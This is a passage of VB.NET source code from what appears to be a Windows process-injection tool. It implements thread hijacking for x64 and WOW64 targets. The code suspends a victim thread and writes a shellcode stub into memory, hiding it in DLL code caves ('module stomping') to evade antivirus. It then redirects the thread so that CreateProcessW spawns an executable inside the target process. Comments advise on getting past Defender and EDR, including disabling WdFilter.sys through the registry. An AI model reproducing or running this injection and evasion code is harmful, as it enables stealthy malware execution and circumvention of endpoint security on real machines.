                Dim cmdBytes() As Byte = System.Text.Encoding.Unicode.GetBytes(commandLine & Chr(0))
                WriteProcessMemory(hProcess, remoteCmdLine, cmdBytes, CUInt(cmdBytes.Length), written)
                stringsEnd += ((cmdBytes.Length + 7) \ 8) * 8
            End If

            Dim remoteSiAddr As New IntPtr(remoteExtra.ToInt64() + stringsEnd)
            Dim remotePiAddr As New IntPtr(remoteSiAddr.ToInt64() + siSize)

            Dim siBytes(siSize - 1) As Byte
            BitConverter.GetBytes(CUInt(siSize)).CopyTo(siBytes, 0)
            WriteProcessMemory(hProcess, remoteSiAddr, siBytes, CUInt(siSize), written)

            Dim gleAddr As IntPtr = GetRemoteFunctionAddress(processId, "kernel32.dll", "GetLastError", Nothing)
            If gleAddr = IntPtr.Zero Then gleAddr = GetRemoteFunctionAddress(processId, "kernelbase.dll", "GetLastError", Nothing)

            ' ── Suspend + read context BEFORE writing the stub ────────────────────
            ' We need origRSP to (1) compute newRSP such that the stub's final RET restores
            ' RSP to origRSP exactly, and (2) pick the stub's rspAdj alignment class so
            ' "call r11" fires with RSP 16-aligned. Both invariants must hold together:
            '   after ret: RSP = newRSP + 8, so newRSP = origRSP - 8 (unconditional).
            '   before call r11: RSP ≡ 0 mod 16, so rspAdj mod 16 = (8 - (newRSP mod 16)) mod 16.
            ' Do NOT adjust newRSP with an extra -8 to force entry alignment: newRSP is
            ' fixed by the RET invariant, so any extra tweak leaves RSP off by 8 after
            ' the stub returns and the thread crashes on the next ret. Alignment must
            ' be achieved via rspAdj instead.
            If SuspendThread(hThread) = UInteger.MaxValue Then
                Return InjectionResult.Fail("SuspendThread failed.", Marshal.GetLastWin32Error())
            End If
            threadSuspended = True

            rawCtx = Marshal.AllocHGlobal(CONTEXT64_SIZE + 16)
            Dim aligned As IntPtr = New IntPtr((rawCtx.ToInt64() + 15) And Not 15L)
            Marshal.Copy(New Byte(CONTEXT64_SIZE - 1) {}, 0, aligned, CONTEXT64_SIZE)
            Marshal.WriteInt32(aligned, CTX_FLAGS_OFF, CInt(CONTEXT_FULL))

            If Not GetThreadContext(hThread, aligned) Then
                Return InjectionResult.Fail("GetThreadContext failed.", Marshal.GetLastWin32Error())
            End If

            origRIP = Marshal.ReadInt64(aligned, CTX_RIP_OFF)
            origRSP = Marshal.ReadInt64(aligned, CTX_RSP_OFF)
            origRCX = Marshal.ReadInt64(aligned, CTX_RCX_OFF)
            AppUtils.DebugLog("ThreadHijack", $"Original RIP=0x{origRIP:X}  RSP=0x{origRSP:X}", debugAction)

            Dim newRSP As Long = origRSP - 8
            ' If origRSP mod 16 = 0 (thread suspended inside an aligned frame), newRSP mod 16 = 8,
            ' matching the CRT entry convention → stub uses rspAdj mod 16 = 0 (entryRspMod16Is0=False).
            ' If origRSP mod 16 = 8 (thread suspended right at a syscall/call boundary — the common
            ' case for threads parked in ntdll syscall stubs), newRSP mod 16 = 0 → stub must use
            ' rspAdj mod 16 = 8 (entryRspMod16Is0=True) so "call r11" still lands on a 16-aligned RSP.
            Dim entryRspMod16Is0 As Boolean = ((newRSP And 15L) = 0L)

            ' Rebuild stub now that we know both the real remoteStruct address AND the
            ' correct alignment flag.  Length is invariant to the flag (see BuildCallStub64).
            stub = BuildCallStub64(argCount,
                                   hijackStructAddr:=remoteStruct.ToInt64(),
                                   entryRspMod16Is0:=entryRspMod16Is0)

            ' Write stub to the chosen location.
            ' Stomp path: flip the cave RX→RWX, write, flip back.  Some pages at PE section
            ' boundaries reject VirtualProtectEx with STATUS_CONFLICTING_ADDRESSES (Win32 487)
            ' even though VirtualQueryEx says they are valid — retry with the next cave in that
            ' case, up to 8 times.  Falls back to anonymous allocation if all caves are rejected.
            If isModuleStomp Then
                Dim stompOk As Boolean = False
                Dim nextSearch As Long = remoteBlob.ToInt64() + 1
                Dim stompAttempts As Integer = 0
                Do While Not stompOk AndAlso stompAttempts < 8
                    stompAttempts += 1
                    Dim stompOldProt As UInteger = 0
                    If VirtualProtectEx(hProcess, remoteBlob, CUInt(stubLen), PAGE_EXECUTE_READWRITE, stompOldProt) Then
                        Dim blobWritten As UInteger = 0
                        If Not WriteProcessMemory(hProcess, remoteBlob, stub, CUInt(stubLen), blobWritten) Then
                            Dim wOld As UInteger = 0
                            VirtualProtectEx(hProcess, remoteBlob, CUInt(stubLen), PAGE_EXECUTE_READ, wOld)
                            Return InjectionResult.Fail("WriteProcessMemory failed for stomped DLL stub.", Marshal.GetLastWin32Error())
                        End If
                        Dim flipOld As UInteger = 0
                        VirtualProtectEx(hProcess, remoteBlob, CUInt(stubLen), PAGE_EXECUTE_READ, flipOld)
                        AppUtils.DebugLog("ThreadHijack", $"Module stomp:stub written to cave @ 0x{remoteBlob.ToInt64():X} (attempt {stompAttempts})", debugAction)
                        stompOk = True
                        stompWritten = True
                    Else
                        Dim vpErr As Integer = Marshal.GetLastWin32Error()
                        AppUtils.DebugLog("ThreadHijack", $"Module stomp:cave @ 0x{remoteBlob.ToInt64():X} rejected by VirtualProtectEx (err={vpErr}) — trying next.", debugAction)
                        stompOriginalBytes = Nothing
                        Dim nextCave As IntPtr = FindModuleStompTarget(hProcess, stubLen, stompOriginalBytes, debugAction, nextSearch)
                        If nextCave <> IntPtr.Zero Then
                            nextSearch = nextCave.ToInt64() + 1
                            remoteBlob = nextCave
                        Else
                            Exit Do  ' no more caves
                        End If
                    End If
                Loop
                If Not stompOk Then
                    ' Every cave rejected VirtualProtectEx — fall back to anonymous allocation.
                    ' The anonymous stub will likely be detected by AV.
                    AppUtils.DebugLog("ThreadHijack", "Module stomp:no protectable cave found — falling back to anonymous allocation (AV may detect).", debugAction)
                    isModuleStomp = False
                    stompOriginalBytes = Nothing
                    remoteBlob = VirtualAllocEx(hProcess, IntPtr.Zero, CUInt(stubLen), MEM_COMMIT Or MEM_RESERVE, PAGE_READWRITE)
                    If remoteBlob = IntPtr.Zero Then Return InjectionResult.Fail("VirtualAllocEx fallback failed for shellcode.", Marshal.GetLastWin32Error())
                End If
            End If

            ' Anonymous allocation: stub is in RW memory; write it here.
            ' (Also handles fallback from module stomp when all caves were rejected.)
            If Not isModuleStomp Then
                Dim blobWritten As UInteger = 0
                If Not WriteProcessMemory(hProcess, remoteBlob, stub, CUInt(stubLen), blobWritten) Then
                    Return InjectionResult.Fail("WriteProcessMemory failed for shellcode.", Marshal.GetLastWin32Error())
                End If
            End If

            ' Build and write param struct to remoteStruct (writable allocation).
            ' SENTINEL in retVal slot lets us detect completion without a separate flag.
            Const SENTINEL As Long = &H5EF7_5EF7_5EF7_5EF7L
            Dim args() As Long = {remoteExePath.ToInt64(), remoteCmdLine.ToInt64(),
                                   0L, 0L, 0L, CLng(dwCreationFlags), 0L, 0L,
                                   remoteSiAddr.ToInt64(), remotePiAddr.ToInt64()}
            Dim structData(structSize - 1) As Byte
            System.Buffer.BlockCopy(BitConverter.GetBytes(funcAddr.ToInt64()), 0, structData, 0, 8)
            System.Buffer.BlockCopy(BitConverter.GetBytes(gleAddr.ToInt64()), 0, structData, 8, 8)
            System.Buffer.BlockCopy(BitConverter.GetBytes(SENTINEL), 0, structData, 16, 8)
            ' [24] = lastError, left zero
            For i As Integer = 0 To argCount - 1
                System.Buffer.BlockCopy(BitConverter.GetBytes(args(i)), 0, structData, 32 + i * 8, 8)
            Next
            Dim structWritten As UInteger = 0
            If Not WriteProcessMemory(hProcess, remoteStruct, structData, CUInt(structSize), structWritten) Then
                Return InjectionResult.Fail("WriteProcessMemory failed for param struct.", Marshal.GetLastWin32Error())
            End If

            ' For anonymous allocation only: flip stub pages from RW to RX.
            ' For module stomp the cave is already RX (flipped back immediately after writing).
            If Not isModuleStomp Then
                Dim oldProt As UInteger = 0
                If Not VirtualProtectEx(hProcess, remoteBlob, CUInt(stubLen), PAGE_EXECUTE_READ, oldProt) Then
                    Dim vpErr As Integer = Marshal.GetLastWin32Error()
                    Return InjectionResult.Fail(
                        "VirtualProtectEx RW→RX failed — Arbitrary Code Guard or another Exploit Guard policy " &
                        "is blocking dynamic code execution in the target process. " &
                        "Thread hijack cannot proceed.", vpErr)
                End If
                AppUtils.DebugLog("ThreadHijack", $"VirtualProtectEx RW→RX succeeded (old prot=0x{oldProt:X})", debugAction)
            End If
            AppUtils.DebugLog("ThreadHijack", $"Stub @ 0x{remoteBlob.ToInt64():X}  struct @ 0x{remoteStruct.ToInt64():X}", debugAction)

            ' ── Hijack: point the (already-suspended) thread at the stub ──────────
            ' Write origRIP at [newRSP] so the stub's final RET restores the thread.
            ' The stub was built above with entryRspMod16Is0 chosen from origRSP so its
            ' "call r11" fires 16-aligned AND its epilogue lands RSP back at origRSP.
            If Not WriteProcessMemory(hProcess, New IntPtr(newRSP), BitConverter.GetBytes(origRIP), 8UI, written) Then
                Return InjectionResult.Fail("WriteProcessMemory failed for return address.", Marshal.GetLastWin32Error())
            End If

            ' No register carries the struct pointer — it is baked into the stub as an
            ' absolute imm64.  Only RIP and RSP need to be redirected.
            Marshal.WriteInt64(aligned, CTX_RSP_OFF, newRSP)
            Marshal.WriteInt64(aligned, CTX_RIP_OFF, remoteBlob.ToInt64())

            If Not SetThreadContext(hThread, aligned) Then
                Return InjectionResult.Fail("SetThreadContext failed.", Marshal.GetLastWin32Error())
            End If

            contextHijacked = True
            ResumeThread(hThread)
            threadSuspended = False

            ' Nudge the thread out of kernel waits.
            ' NtAlertThread wakes alertable waits (SleepEx, WaitForSingleObjectEx, etc.).
            ' PostThreadMessage wakes GetMessage / MsgWaitForMultipleObjects — the most
            ' common case for main/UI threads.  WM_NULL (0) is a safe no-op message.
            ' Both are harmless if the thread has already moved past its wait.
            NtAlertThread(hThread)
            PostThreadMessage(targetTid, 0UI, IntPtr.Zero, IntPtr.Zero)

            AppUtils.DebugLog("ThreadHijack", "Thread hijacked and resumed — polling for stub completion...", debugAction)

            ' ── Poll for stub completion ───────────────────────────────────────────
            ' retVal lives at remoteStruct+0x10.  Sentinel → changed means done.
            ' Also poll the process handle (SYNCHRONIZE) to detect early termination —
            ' if the target dies during stub execution ReadProcessMemory returns zeros
            ' which never matches the sentinel, causing a false 15-second timeout.
            Dim pollBuf(7) As Byte
            Dim pollRead As Integer = 0
            Dim sw = Diagnostics.Stopwatch.StartNew()
            Do
                Threading.Thread.Sleep(50)

                ' Bail immediately if the target process has exited.
                If WaitForSingleObject(hProcess, 0UI) = WAIT_OBJECT_0 Then
                    contextHijacked = False
                    Dim procExitCode As UInteger = 0
                    GetExitCodeProcess(hProcess, procExitCode)

                    ' Read retVal (struct+0x10) and progress beacon (struct+0x18).
                    ' The stub writes 0x20000001 to struct+0x18 just before call r11,
                    ' then overwrites it with GetLastError after the call returns.
                    ' If SENTINEL + beacon=0x20000001  → crash was INSIDE the callee
                    ' If SENTINEL + beacon=0           → crash was in stub setup (before call)
                    Dim diagBuf(15) As Byte  ' read 16 bytes: [+0x10] retVal + [+0x18] beacon
                    Dim diagRead As Integer = 0
                    Rpm(hProcess, New IntPtr(remoteStruct.ToInt64() + 16), diagBuf, 16, diagRead)
                    Dim rpmErr As Integer = Marshal.GetLastWin32Error()
                    Dim retValAtDeath As Long = If(diagRead >= 8, BitConverter.ToInt64(diagBuf, 0), SENTINEL)
                    Dim beaconAtDeath As UInteger = If(diagRead >= 12, BitConverter.ToUInt32(diagBuf, 8), 0UI)
                    Dim stubProgress As String
                    If diagRead < 8 Then
                        stubProgress = $"retVal unreadable (RPM returned {diagRead} bytes, err={rpmErr}) — struct may have been freed or process memory inaccessible"
                    ElseIf retValAtDeath <> SENTINEL Then
                        stubProgress = $"retVal=0x{retValAtDeath:X} — CreateProcessW returned before the process died"
                    ElseIf beaconAtDeath = &H20000001UI Then
                        stubProgress = "retVal still SENTINEL, beacon=0x20000001 — crash INSIDE CreateProcessW (stub reached call r11)"
                    ElseIf beaconAtDeath = &H10000001UI Then
                        stubProgress = "retVal still SENTINEL, beacon=0x10000001 — crash after prologue but BEFORE call r11 (stack args, register args, or XMM setup)"
                    ElseIf beaconAtDeath = 0 Then
                        stubProgress = $"retVal still SENTINEL, beacon=0 (RPM read {diagRead} bytes) — crash in PUSH RBP / SUB RSP (invalid RSP?), OR RPM returned stale zeros"
                    Else
                        stubProgress = $"retVal still SENTINEL, beacon=0x{beaconAtDeath:X} — unexpected beacon value (GetLastError result?)"
                    End If

                    ' Post-mortem: try to read PROCESS_INFORMATION to detect a child PID.
                    ' Windows may still allow RPM briefly after exit while our handle is open.
                    ' A long elapsed time (>500 ms) before death makes this especially worth
                    ' trying — CreateProcessW probably ran and may have assigned a child PID
                    ' before the parent was killed.
                    Dim piPostMortem(piSize - 1) As Byte
                    Dim piPMRead As Integer = 0
                    Dim earlySpawnNote As String = ""
                    If Rpm(hProcess, remotePiAddr, piPostMortem, piSize, piPMRead) AndAlso piPMRead >= 20 Then
                        Dim childPidAtDeath As UInteger = BitConverter.ToUInt32(piPostMortem, 16)
                        If childPidAtDeath <> 0 Then
                            earlySpawnNote = $" Child PID {childPidAtDeath} found in PROCESS_INFORMATION — spawn likely succeeded before parent died."
                            AppUtils.DebugLog("ThreadHijack", $"Post-mortem: child PID {childPidAtDeath} detected in PROCESS_INFORMATION.", debugAction)
                        End If
                    End If

                    Dim elapsed As Integer = CInt(sw.Elapsed.TotalMilliseconds)
                    Dim avHint As String =
                        If(elapsed > 500,
                           $"Elapsed {elapsed} ms and RPM err={rpmErr} — stub likely reached NtCreateUserProcess;" & vbCrLf &
                           "WdFilter.sys kernel callback (PsSetCreateProcessNotifyRoutine) may have killed the process and torn down its address space." & vbCrLf &
                           "Disabling user-mode Defender (BM/RTP) is insufficient; WdFilter.sys remains active." & vbCrLf &
                           "To test: set HKLM\SYSTEM\CurrentControlSet\Services\WdFilter Start=4 and reboot, or try a benign payload (notepad.exe).",
                           If(isModuleStomp,
                              "Module stomp active — AV likely hooking NtCreateUserProcess directly and terminating on detection.",
                              "AV/EDR likely killed it due to non-image-backed code execution."))
                    Return InjectionResult.Fail(
                        $"Target process terminated {elapsed} ms after resume (exit code 0x{procExitCode:X8})." & vbCrLf &
                        stubProgress & "." &
                        If(earlySpawnNote.Length > 0, vbCrLf & earlySpawnNote.TrimStart(), "") & vbCrLf &
                        avHint)
                End If

                Rpm(hProcess, New IntPtr(remoteStruct.ToInt64() + 16), pollBuf, 8, pollRead)
                If BitConverter.ToInt64(pollBuf, 0) <> SENTINEL Then Exit Do
                If sw.Elapsed.TotalSeconds >= 15.0 Then
                    ' Suspend and check whether the stub actually started executing.
                    ' If it did (RSP moved below origRSP), forcibly restoring the context
                    ' would abandon CreateProcessW mid-call, leaving its internal locks
                    ' held and corrupting the process.  In that case we leave the context
                    ' alone — the stub will eventually finish or the process will crash on
                    ' its own (likely AV/EDR termination rather than our restore).
                    SuspendThread(hThread)
                    Dim stubStarted As Boolean = False
                    Dim chkRaw As IntPtr = Marshal.AllocHGlobal(CONTEXT64_SIZE + 16)
                    Try
                        Dim chkAligned As IntPtr = New IntPtr((chkRaw.ToInt64() + 15) And Not 15L)
                        Marshal.Copy(New Byte(CONTEXT64_SIZE - 1) {}, 0, chkAligned, CONTEXT64_SIZE)
                        Marshal.WriteInt32(chkAligned, CTX_FLAGS_OFF, CInt(CONTEXT_FULL))
                        If GetThreadContext(hThread, chkAligned) Then
                            Dim curRSP As Long = Marshal.ReadInt64(chkAligned, CTX_RSP_OFF)
                            Dim curRIP As Long = Marshal.ReadInt64(chkAligned, CTX_RIP_OFF)
                            ' Compare against newRSP (the value we SET via SetThreadContext), not origRSP.
                            ' The stub's first instruction is "push rbp" which moves RSP from newRSP to
                            ' newRSP-8.  If curRSP = newRSP the stub is at entry but hasn't executed
                            ' a single byte yet — SetThreadContext already made RSP < origRSP, so the
                            ' old "curRSP < origRSP" check was a false positive in this case.
                            stubStarted = curRSP < newRSP
                            AppUtils.DebugLog("ThreadHijack", $"Timeout check: curRIP=0x{curRIP:X}  curRSP=0x{curRSP:X}  newRSP=0x{newRSP:X}  origRSP=0x{origRSP:X}  stubStarted={stubStarted}", debugAction)
                        End If
                    Finally
                        Marshal.FreeHGlobal(chkRaw)
                    End Try

                    If stubStarted Then
                        ' Stub has executed at least one instruction (push rbp moved RSP below newRSP).
                        ' Restoring origRSP/origRIP now would abandon CreateProcessW mid-call and leave
                        ' kernel locks held, corrupting the process.  Leave the thread running.
                        ResumeThread(hThread)
                        contextHijacked = False
                        Return InjectionResult.Fail("Thread hijack timed out while stub was mid-execution — context not restored to avoid corruption.")
                    Else
                        ' Stub never executed (RSP = newRSP — stub is at entry point, push rbp not yet run).
                        ' The thread is likely stuck in a non-alertable kernel wait and did not return to
                        ' user mode within 15 s.  Restoring origRIP/origRSP is safe here.
                        AppUtils.DebugLog("ThreadHijack", "Timed out — stub at entry (push rbp not yet executed); restoring original thread context.", debugAction)
                        Marshal.WriteInt64(aligned, CTX_RIP_OFF, origRIP)
                        Marshal.WriteInt64(aligned, CTX_RSP_OFF, origRSP)
                        Marshal.WriteInt64(aligned, CTX_RCX_OFF, origRCX)
                        SetThreadContext(hThread, aligned)
                        ResumeThread(hThread)
                        contextHijacked = False
                        Return InjectionResult.Fail("Thread hijack timed out — stub did not execute within 15 s (thread may be in a non-alertable kernel wait).")
                    End If
                End If
            Loop

            contextHijacked = False  ' stub RETs naturally; context already restored

            Dim b8(7) As Byte
            Dim read As Integer = 0
            Rpm(hProcess, New IntPtr(remoteStruct.ToInt64() + 16), b8, 8, read)
            Dim retVal As Long = BitConverter.ToInt64(b8, 0)
            Rpm(hProcess, New IntPtr(remoteStruct.ToInt64() + 24), b8, 8, read)
            Dim lastErr As Long = BitConverter.ToInt64(b8, 0)
            AppUtils.DebugLog("ThreadHijack", $"CreateProcessW (hijack): retVal={retVal} lastError={lastErr}", debugAction)

            If retVal = 0 Then
                Dim errMsg As String = If(lastErr = 0,
                    "CreateProcessW returned FALSE with GetLastError=0 — likely blocked by an AV/EDR hook.",
                    "CreateProcessW returned FALSE in target process.")
                Return InjectionResult.Fail(errMsg, CInt(lastErr))
            End If

            Dim piBytes(piSize - 1) As Byte
            Rpm(hProcess, remotePiAddr, piBytes, piSize, read)
            Dim spawnedPid As UInteger = BitConverter.ToUInt32(piBytes, 16)  ' dwProcessId @ offset 16 in x64 PI

            Return New InjectionResult With {
                .Succeeded = True,
                .Message = $"EXE spawned via thread hijack. Spawned PID: {spawnedPid}",
                .SpawnedProcessId = spawnedPid
            }
        Finally
            ' We now suspend the thread BEFORE writing the stub (to build with the correct
            ' entry-RSP alignment).  Any failure between SuspendThread and the final
            ' SetThreadContext must resume the thread to avoid stranding it suspended.
            If threadSuspended Then ResumeThread(hThread)
            If rawCtx <> IntPtr.Zero Then Marshal.FreeHGlobal(rawCtx)
            If remoteBlob <> IntPtr.Zero Then
                If isModuleStomp Then
                    ' Only restore if we actually wrote stub bytes to the cave.
                    ' stompWritten=False means VirtualProtectEx failed before any write — nothing to restore.
                    If stompWritten AndAlso stompOriginalBytes IsNot Nothing Then
                        Dim restOld As UInteger = 0
                        VirtualProtectEx(hProcess, remoteBlob, CUInt(stubLen), PAGE_EXECUTE_READWRITE, restOld)
                        Dim restWritten As UInteger = 0
                        WriteProcessMemory(hProcess, remoteBlob, stompOriginalBytes, CUInt(stubLen), restWritten)
                        VirtualProtectEx(hProcess, remoteBlob, CUInt(stubLen), PAGE_EXECUTE_READ, restOld)
                        AppUtils.DebugLog("ThreadHijack", $"Module stomp:original DLL bytes restored at 0x{remoteBlob.ToInt64():X}", debugAction)
                    End If
                Else
                    VirtualFreeEx(hProcess, remoteBlob, 0UI, MEM_RELEASE)
                End If
            End If
            If remoteStruct <> IntPtr.Zero Then VirtualFreeEx(hProcess, remoteStruct, 0UI, MEM_RELEASE)
            If remoteExtra <> IntPtr.Zero Then VirtualFreeEx(hProcess, remoteExtra, 0UI, MEM_RELEASE)
            CloseHandle(hThread)
            CloseHandle(hProcess)
        End Try
    End Function

    ' ─────────────────────────────────────────────────────────────────────────
    ' 32-bit (WOW64) twin of HijackThreadInjectExe.  Structural mirror of the x64
    ' impl above with these substitutions:
    '   • Wow64Get/SetThreadContext + WOW64_CONTEXT (0x2CC bytes) — the x64
    '     Get/SetThreadContext APIs return the WOW64 emulation-layer x64 context,
    '     whose RIP/RSP live in the wow64cpu trampoline, not in the x86 program.
    '   • Param struct is DWORDs: funcAddr@0, gleAddr@4, retVal@8, lastError@12,
    '     args@16.  4-byte sentinel 0x5EF75EF7.
    '   • x86 STARTUPINFOW = 68 bytes, PROCESS_INFORMATION = 16 bytes, PID @ PI+8.
    '   • newESP = origESP - 4 (write 4-byte origEIP as the return address).  No
    '     16-byte alignment dance — 32-bit MSVC ABI aligns callee-side, not caller.
    '   • Progress beacons the stub writes to [esi+0xC]: 0x10000001 past prologue,
    '     0x20000001 immediately before call — same values as x64 for cross-arch
    '     grep-ability in traces.
    '   • Module stomp cave finder is restricted to < 4 GB so the stub is
    '     reachable from a 32-bit EIP.
    Private Function HijackThreadInjectExe32Impl(processId As Integer,
                                                  exePath As String,
                                                  commandLine As String,
                                                  dwCreationFlags As UInteger,
                                                  debugAction As Action(Of String)) As InjectionResult

        ' Resolve CreateProcessW.  GetRemoteFunctionAddress uses
        ' TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32 and returns the module's on-disk
        ' path, so for a WOW64 target it naturally lands on the x86 SysWOW64 DLL
        ' (WOW64 processes do not load an x64 kernel32/kernelbase at all).
        Dim funcAddr As IntPtr = GetRemoteFunctionAddress(processId, "kernelbase.dll", "CreateProcessW", Nothing)
        Dim funcDll As String = "kernelbase.dll"
        If funcAddr = IntPtr.Zero Then
            funcAddr = GetRemoteFunctionAddress(processId, "kernel32.dll", "CreateProcessW", Nothing)
            funcDll = "kernel32.dll"
        End If
        If funcAddr = IntPtr.Zero Then Return InjectionResult.Fail("Could not resolve CreateProcessW in target process.")
        AppUtils.DebugLog("ThreadHijack", $"Resolved CreateProcessW @ 0x{funcAddr.ToInt64():X} in PID {processId} (from {funcDll}) [WOW64]", debugAction)

        ' ── Thread selection ─────────────────────────────────────────────────
        ' Same tiering as the x64 impl (UI thread → highest ESP → last resort),
        ' but read the x86 ESP via Wow64GetThreadContext.  The x64 CONTEXT for a
        ' WOW64 thread has RSP pointing into wow64cpu's emulation stack, which
        ' does NOT reflect where the x86 program actually is.
        Dim targetTid As UInteger = 0
        Dim bestESP As Long = -1
        Dim bestIsUI As Boolean = False
        Dim scanCtx As IntPtr = Marshal.AllocHGlobal(WOW64_CONTEXT_SIZE)
        Try
            Dim snap As IntPtr = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0UI)
            If snap <> New IntPtr(-1) Then
                Try
                    Dim te As New THREADENTRY32()
                    te.dwSize = CUInt(Marshal.SizeOf(te))
                    If Thread32First(snap, te) Then
                        Do
                            If te.th32OwnerProcessID = CUInt(processId) Then
                                Dim hasWnd As Boolean = False
                                EnumThreadWindows(te.th32ThreadID,
                                                  Function(hWnd As IntPtr, lp As IntPtr) As Boolean
                                                      hasWnd = True
                                                      Return False
                                                  End Function,
                                                  IntPtr.Zero)

                                Dim hScan As IntPtr = OpenThread(THREAD_SUSPEND_RESUME Or THREAD_GET_CONTEXT, False, te.th32ThreadID)
                                If hScan <> IntPtr.Zero Then
                                    If SuspendThread(hScan) <> UInteger.MaxValue Then
                                        Marshal.Copy(New Byte(WOW64_CONTEXT_SIZE - 1) {}, 0, scanCtx, WOW64_CONTEXT_SIZE)
                                        Marshal.WriteInt32(scanCtx, WOW64_CTX_FLAGS_OFF, CInt(WOW64_CONTEXT_CONTROL))
                                        If Wow64GetThreadContext(hScan, scanCtx) Then
                                            Dim espU As UInteger = CUInt(Marshal.ReadInt32(scanCtx, WOW64_CTX_ESP_OFF))
                                            Dim esp As Long = CLng(espU)
                                            Dim better As Boolean =
                                                (hasWnd AndAlso Not bestIsUI) OrElse
                                                (hasWnd = bestIsUI AndAlso esp > bestESP)
                                            If better Then
                                                bestESP = esp
                                                bestIsUI = hasWnd
                                                targetTid = te.th32ThreadID
                                            End If
                                        End If
                                        ResumeThread(hScan)
                                    End If
                                    CloseHandle(hScan)
                                End If
                            End If
                        Loop While Thread32Next(snap, te)
                    End If
                Finally
                    CloseHandle(snap)
                End Try
            End If
        Finally
            Marshal.FreeHGlobal(scanCtx)
        End Try

        If targetTid = 0 Then Return InjectionResult.Fail("No suitable thread found in target process.")
        AppUtils.DebugLog("ThreadHijack", $"Targeting thread ID {targetTid} (ESP=0x{bestESP:X} isUI={bestIsUI}) [WOW64]", debugAction)

        Dim access As UInteger = PROCESS_VM_OPERATION Or PROCESS_VM_WRITE Or PROCESS_VM_READ Or PROCESS_QUERY_LIMITED_INFORMATION Or SYNCHRONIZE
        Dim hProcess As IntPtr = OpenProcess(access, False, CUInt(processId))
        If hProcess = IntPtr.Zero Then
            Return InjectionResult.Fail($"OpenProcess failed for PID {processId}.", Marshal.GetLastWin32Error())
        End If

        Dim threadAccess As UInteger = THREAD_SUSPEND_RESUME Or THREAD_GET_CONTEXT Or THREAD_SET_CONTEXT Or THREAD_QUERY_INFORMATION
        Dim hThread As IntPtr = OpenThread(threadAccess, False, targetTid)
        If hThread = IntPtr.Zero Then
            CloseHandle(hProcess)
            Return InjectionResult.Fail($"OpenThread failed for TID {targetTid}.", Marshal.GetLastWin32Error())
        End If

        Const argCount As Integer = 10  ' CreateProcessW
        ' Build with placeholder (1) for stub-length estimation.  Rebuilt below with
        ' the real remoteStruct address baked in as an imm32 (see BuildCallStub32).
        Dim stub() As Byte = BuildCallStub32(argCount, CallingConvention32.Stdcall, hijackStructAddr:=1UI)
        Dim stubLen As Integer = stub.Length
        Dim structSize As Integer = 16 + argCount * 4  ' header (funcAddr, gleAddr, retVal, lastErr) + args

        Const siSize As Integer = 68   ' sizeof(STARTUPINFOW) x86
        Const piSize As Integer = 16   ' sizeof(PROCESS_INFORMATION) x86
        Dim extraSize As Integer = 4096 + siSize + piSize

        Dim remoteBlob As IntPtr = IntPtr.Zero
        Dim remoteStruct As IntPtr = IntPtr.Zero
        Dim remoteExtra As IntPtr = IntPtr.Zero
        Dim wowCtx As IntPtr = IntPtr.Zero
        Dim origEIP As UInteger = 0
        Dim origESP As UInteger = 0
        Dim origECX As UInteger = 0
        Dim contextHijacked As Boolean = False
        Dim threadSuspended As Boolean = False
        Dim stompOriginalBytes As Byte() = Nothing
        Dim isModuleStomp As Boolean = False
        Dim stompWritten As Boolean = False
        Try
            ' Prefer module stomping.  For a WOW64 target we restrict the scan to < 4 GB
            ' so caves in wow64.dll / wow64cpu.dll / ntdll64.dll (all above 4 GB) are
            ' never picked — an x86 EIP cannot address them.
            Dim stompCave As IntPtr = FindModuleStompTarget(hProcess, stubLen, stompOriginalBytes, debugAction, 0, low4GBOnly:=True)
            If stompCave <> IntPtr.Zero Then
                remoteBlob = stompCave
                isModuleStomp = True
                AppUtils.DebugLog("ThreadHijack", "Module stomp:stub will execute from image-backed x86 DLL memory.", debugAction)
            Else
                AppUtils.DebugLog("ThreadHijack", "No x86 DLL code cave found — falling back to anonymous allocation (AV may detect).", debugAction)
                remoteBlob = VirtualAllocEx(hProcess, IntPtr.Zero, CUInt(stubLen), MEM_COMMIT Or MEM_RESERVE, PAGE_READWRITE)
                If remoteBlob = IntPtr.Zero Then Return InjectionResult.Fail("VirtualAllocEx failed for shellcode.", Marshal.GetLastWin32Error())
            End If

            remoteStruct = VirtualAllocEx(hProcess, IntPtr.Zero, CUInt(structSize), MEM_COMMIT Or MEM_RESERVE, PAGE_READWRITE)
            If remoteStruct = IntPtr.Zero Then Return InjectionResult.Fail("VirtualAllocEx failed for param struct.", Marshal.GetLastWin32Error())

            remoteExtra = VirtualAllocEx(hProcess, IntPtr.Zero, CUInt(extraSize), MEM_COMMIT Or MEM_RESERVE, PAGE_READWRITE)
            If remoteExtra = IntPtr.Zero Then Return InjectionResult.Fail("VirtualAllocEx failed for strings/structs.", Marshal.GetLastWin32Error())

            ' Write EXE path string.
            Dim pathBytes() As Byte = System.Text.Encoding.Unicode.GetBytes(exePath & Chr(0))
            Dim remoteExePath As New IntPtr(remoteExtra.ToInt64())
            Dim written As UInteger = 0
            If Not WriteProcessMemory(hProcess, remoteExePath, pathBytes, CUInt(pathBytes.Length), written) Then
                Return InjectionResult.Fail("WriteProcessMemory failed for EXE path string.", Marshal.GetLastWin32Error())
            End If

            Dim remoteCmdLine As IntPtr = IntPtr.Zero
            Dim stringsEnd As Integer = ((pathBytes.Length + 7) \ 8) * 8
            If commandLine IsNot Nothing Then
                remoteCmdLine = New IntPtr(remoteExtra.ToInt64() + stringsEnd)
                Dim cmdBytes() As Byte = System.Text.Encoding.Unicode.GetBytes(commandLine & Chr(0))
                WriteProcessMemory(hProcess, remoteCmdLine, cmdBytes, CUInt(cmdBytes.Length), written)
                stringsEnd += ((cmdBytes.Length + 7) \ 8) * 8
            End If

            Dim remoteSiAddr As New IntPtr(remoteExtra.ToInt64() + stringsEnd)
            Dim remotePiAddr As New IntPtr(remoteSiAddr.ToInt64() + siSize)

            Dim siBytes(siSize - 1) As Byte
            BitConverter.GetBytes(CUInt(siSize)).CopyTo(siBytes, 0)
            WriteProcessMemory(hProcess, remoteSiAddr, siBytes, CUInt(siSize), written)

            Dim gleAddr As IntPtr = GetRemoteFunctionAddress(processId, "kernel32.dll", "GetLastError", Nothing)
            If gleAddr = IntPtr.Zero Then gleAddr = GetRemoteFunctionAddress(processId, "kernelbase.dll", "GetLastError", Nothing)

            ' ── Suspend + read x86 context ────────────────────────────────────
            If SuspendThread(hThread) = UInteger.MaxValue Then
                Return InjectionResult.Fail("SuspendThread failed.", Marshal.GetLastWin32Error())
            End If
            threadSuspended = True

